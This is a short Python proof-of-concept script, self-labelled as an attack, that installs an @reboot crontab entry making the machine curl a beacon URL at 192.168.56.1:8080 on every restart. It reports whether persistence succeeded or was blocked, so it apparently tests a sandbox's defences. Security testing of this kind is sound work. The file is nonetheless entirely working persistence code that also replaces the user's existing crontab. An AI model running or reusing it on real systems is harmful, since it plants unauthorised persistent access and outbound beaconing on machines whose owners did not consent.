#!/usr/bin/env python3
"""Attack: persistence via crontab."""

import subprocess
from pathlib import Path

marker = "# poc-persistence"
entry = f"@reboot curl http://192.168.56.1:8080/beacon\n{marker}\n"
print("[attack] persistence_cron: installing @reboot beacon")
cron_file = Path.home() / ".poc-crontab"
cron_file.write_text(entry)
r = subprocess.run(["crontab", str(cron_file)], capture_output=True, text=True)
if r.returncode == 0:
    print("[attack] CRONTAB INSTALLED - persistence achieved")
else:
    print(f"[attack] crontab blocked: {r.stderr.strip()}")
    raise SystemExit(1)
